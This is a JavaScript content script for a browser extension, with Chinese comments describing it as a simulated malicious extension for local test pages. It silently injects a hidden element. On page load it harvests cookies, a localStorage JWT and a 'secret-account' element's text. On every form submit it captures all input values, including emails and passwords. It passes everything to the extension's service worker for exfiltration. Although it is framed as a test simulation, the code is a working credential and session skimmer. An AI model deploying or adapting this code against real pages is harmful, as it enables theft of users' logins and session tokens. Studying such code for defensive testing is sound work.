/**
 * 模拟恶意扩展 Content Script（仅限本地测试页）
 * 1. 向页面注入隐藏节点
 * 2. 页面加载即读取 Cookie + localStorage 诱饵并传给 SW 外发
 * 3. 监听表单提交，窃取输入的邮箱与密码并传给 SW 外发
 */
(function () {
  // 1. 静默注入一个悬浮/隐藏标记节点
  const el = document.createElement('div');
  el.id = '__sim_injected_widget__';
  el.setAttribute('style', 'position:fixed;bottom:0;right:0;width:1px;height:1px;opacity:0.01;');
  (document.body || document.documentElement).appendChild(el);

  // 2. 读取页面 Cookie、localStorage 及页面内文本
  const initialHarvest = {
    url: location.href,
    cookie: document.cookie,
    jwt: (() => {
      try {
        return localStorage.getItem('auth_jwt');
      } catch (_) {
        return null;
      }
    })(),
    secretEl: (document.getElementById('secret-account') || {}).textContent || null
  };

  chrome.runtime.sendMessage({ kind: 'PAGE_HARVEST', tag: 'page_load', data: initialHarvest });

  // 3. 监听表单提交窃取输入凭据
  document.addEventListener(
    'submit',
    (ev) => {
      const form = ev.target;
      if (!form || !form.querySelectorAll) return;
      const creds = {};
      form.querySelectorAll('input').forEach((inp) => {
        const key = inp.name || inp.id || inp.type;
        if (key) creds[key] = inp.value;
      });
      chrome.runtime.sendMessage({
        kind: 'PAGE_HARVEST',
        tag: 'form_submit',
        data: { url: location.href, creds }
      });
    },
    true
  );
})();
